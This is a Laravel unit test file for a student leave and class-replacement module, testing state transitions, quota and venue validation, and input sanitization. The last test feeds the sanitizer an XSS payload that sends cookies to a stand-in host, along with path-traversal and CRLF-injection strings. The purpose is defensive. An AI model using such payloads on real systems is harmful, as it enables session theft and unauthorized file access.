<?php

/**
 * Author: Chen Zhi Yi (2509817)
 * Module: Module 3 - Leave Application & Quota Management Unit Tests
 * Description: Unit tests verifying State Pattern lifecycle transitions, invariants,
 *              LeaveManagementService & ClassReplacementManagementService validations,
 *              and LeaveAndReplacementSanitizer defenses against XSS and path traversal.
 */

namespace Tests\Unit;

use App\Models\ClassSession;
use App\Models\CourseOffering;
use App\Models\LeaveQuota;
use App\Models\Student;
use App\Models\Tutor;
use App\Models\Venue;
use App\Models\VenueUnavailability;
use App\Patterns\State\DTO\StateTransitionResult;
use App\Patterns\State\RequestStateContext;
use App\Patterns\State\States\ApprovedRequestState;
use App\Patterns\State\States\CancelledRequestState;
use App\Patterns\State\States\PendingRequestState;
use App\Patterns\State\States\RejectedRequestState;
use App\Services\Leave\ClassReplacementManagementService;
use App\Services\Leave\LeaveAndReplacementSanitizer;
use App\Services\Leave\LeaveManagementService;
use Carbon\Carbon;
use Database\Seeders\AttendChainModule3Seeder;
use DomainException;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Validation\ValidationException;
use InvalidArgumentException;
use Tests\TestCase;

class Module3StatePatternTest extends TestCase
{
    use RefreshDatabase;

    public function test_state_pattern_allows_valid_transitions_from_pending(): void
    {
        $approveCtx = RequestStateContext::fromStatus('pending');
        $this->assertInstanceOf(PendingRequestState::class, $approveCtx->getState());
        $this->assertTrue($approveCtx->getState()->canApprove());
        $this->assertTrue($approveCtx->getState()->canReject());
        $this->assertTrue($approveCtx->getState()->canCancel());

        $result = $approveCtx->approve(1, 'Approved with MC');
        $this->assertSame('pending', $result->previousStatus);
        $this->assertSame('approved', $result->newStatus);
        $this->assertSame('approved', $approveCtx->status());
        $this->assertInstanceOf(ApprovedRequestState::class, $approveCtx->getState());
        $this->assertFalse($approveCtx->getState()->canApprove());
        $this->assertFalse($approveCtx->getState()->canReject());
        $this->assertFalse($approveCtx->getState()->canCancel());

        $rejectCtx = RequestStateContext::fromStatus('pending');
        $rejectResult = $rejectCtx->reject(1, 'Insufficient documentation');
        $this->assertSame('rejected', $rejectResult->newStatus);
        $this->assertSame('rejected', $rejectCtx->status());
        $this->assertInstanceOf(RejectedRequestState::class, $rejectCtx->getState());

        $cancelCtx = RequestStateContext::fromStatus('pending');
        $cancelResult = $cancelCtx->cancel('Withdrawn by student');
        $this->assertSame('cancelled', $cancelResult->newStatus);
        $this->assertSame('cancelled', $cancelCtx->status());
        $this->assertInstanceOf(CancelledRequestState::class, $cancelCtx->getState());
    }

    public function test_state_pattern_blocks_illegal_transitions_from_terminal_states(): void
    {
        $approvedCtx = RequestStateContext::fromStatus('approved');
        $this->expectException(DomainException::class);
        $approvedCtx->approve(1, 'Duplicate approval attempt');
    }

    public function test_state_pattern_blocks_rejection_from_terminal_approved_state(): void
    {
        $approvedCtx = RequestStateContext::fromStatus('approved');
        $this->expectException(DomainException::class);
        $approvedCtx->reject(1, 'Attempting to reject approved request');
    }

    public function test_state_pattern_blocks_transitions_from_cancelled_state(): void
    {
        $cancelledCtx = RequestStateContext::fromStatus('cancelled');
        $this->assertFalse($cancelledCtx->getState()->canApprove());
        $this->assertFalse($cancelledCtx->getState()->canReject());
        $this->assertFalse($cancelledCtx->getState()->canCancel());

        $this->expectException(DomainException::class);
        $cancelledCtx->approve(1, 'Cannot approve cancelled request');
    }

    public function test_state_pattern_rejects_unknown_status_identifier(): void
    {
        $this->expectException(InvalidArgumentException::class);
        RequestStateContext::fromStatus('archived_invalid');
    }

    public function test_leave_management_service_validates_dates_overlap_and_quota(): void
    {
        $this->seed(AttendChainModule3Seeder::class);

        $service = app(LeaveManagementService::class);
        $studentWei = Student::query()->where('student_number', '25WMR09801')->firstOrFail();

        // 1. Overlapping with seeded approved leave (2026-10-13 to 2026-10-14) throws ValidationException
        try {
            $service->validateLeaveApplication($studentWei, [
                'leave_type' => 'medical',
                'start_date' => '2026-10-14',
                'end_date' => '2026-10-15',
            ]);
            $this->fail('Expected ValidationException for overlapping leave dates.');
        } catch (ValidationException $ex) {
            $this->assertArrayHasKey('start_date', $ex->errors());
        }

        // 2. Exceeding remaining annual quota throws ValidationException
        $quota = LeaveQuota::query()->where('student_id', $studentWei->id)->firstOrFail();
        $quota->update(['used_days' => 9, 'pending_days' => 0]);

        try {
            $service->validateLeaveApplication($studentWei, [
                'leave_type' => 'personal',
                'start_date' => '2026-12-01',
                'end_date' => '2026-12-03', // 3 days > 1 remaining day
            ]);
            $this->fail('Expected ValidationException for exceeding quota balance.');
        } catch (ValidationException $ex) {
            $this->assertArrayHasKey('quota', $ex->errors());
        }
    }

    public function test_class_replacement_service_validates_hours_and_venue_conflict(): void
    {
        $this->seed(AttendChainModule3Seeder::class);

        $service = app(ClassReplacementManagementService::class);
        $tutor = Tutor::query()->where('staff_number', 'STF-1042')->firstOrFail();
        $venue = Venue::query()->where('code', 'DK-B204')->firstOrFail();

        $freeSession = ClassSession::query()
            ->whereDoesntHave('classReplacementRequests')
            ->whereHas('timetableSlot.class', fn ($q) => $q->where('tutor_id', $tutor->id))
            ->firstOrFail();

        // 1. Sunday scheduling is rejected
        try {
            $service->validateReplacementRequest(
                originalSession: $freeSession,
                tutor: $tutor,
                proposedDateStr: '2026-11-29', // Sunday
                proposedStartTime: '10:00:00',
                proposedEndTime: '12:00:00',
                proposedVenue: $venue,
                strictConflictRejection: false
            );
            $this->fail('Expected ValidationException for Sunday replacement scheduling.');
        } catch (ValidationException $ex) {
            $this->assertArrayHasKey('proposed_date', $ex->errors());
        }

        // 2. Venue unavailability is flagged
        VenueUnavailability::query()->create([
            'venue_id' => $venue->id,
            'starts_at' => Carbon::parse('2026-12-05 09:00:00'),
            'ends_at' => Carbon::parse('2026-12-05 13:00:00'),
            'reason' => 'Network switch maintenance',
        ]);

        try {
            $service->validateReplacementRequest(
                originalSession: $freeSession,
                tutor: $tutor,
                proposedDateStr: '2026-12-05', // Saturday
                proposedStartTime: '10:00:00',
                proposedEndTime: '12:00:00',
                proposedVenue: $venue,
                strictConflictRejection: true
            );
            $this->fail('Expected ValidationException for strict venue conflict.');
        } catch (ValidationException $ex) {
            $this->assertArrayHasKey('proposed_venue_id', $ex->errors());
        }
    }

    public function test_sanitizer_strips_xss_and_prevents_attachment_path_traversal(): void
    {
        $sanitizer = new LeaveAndReplacementSanitizer();

        $dirtyReason = "<script>fetch('https://evil.test?c='+document.cookie)</script>High fever &amp; clinic visit.\x00";
        $cleanReason = $sanitizer->sanitizeText($dirtyReason);
        $this->assertStringNotContainsString('<script>', $cleanReason);
        $this->assertStringNotContainsString("\x00", $cleanReason);
        $this->assertStringContainsString('High fever', $cleanReason);

        $traversalFile = '../../../../../etc/passwd.sh';
        $cleanFile = $sanitizer->sanitizeAttachmentName($traversalFile);
        $this->assertNotNull($cleanFile);
        $this->assertStringNotContainsString('..', $cleanFile);
        $this->assertStringNotContainsString('/', $cleanFile);
        $this->assertStringEndsWith('.pdf', $cleanFile);

        $traversalRef = "..\\..\\windows\\system32\\cmd.exe\r\nInjected:1";
        $cleanRef = $sanitizer->sanitizeAttachmentReference($traversalRef);
        $this->assertNotNull($cleanRef);
        $this->assertStringNotContainsString('..', $cleanRef);
        $this->assertStringNotContainsString('\\', $cleanRef);
        $this->assertStringNotContainsString("\r", $cleanRef);
    }
}
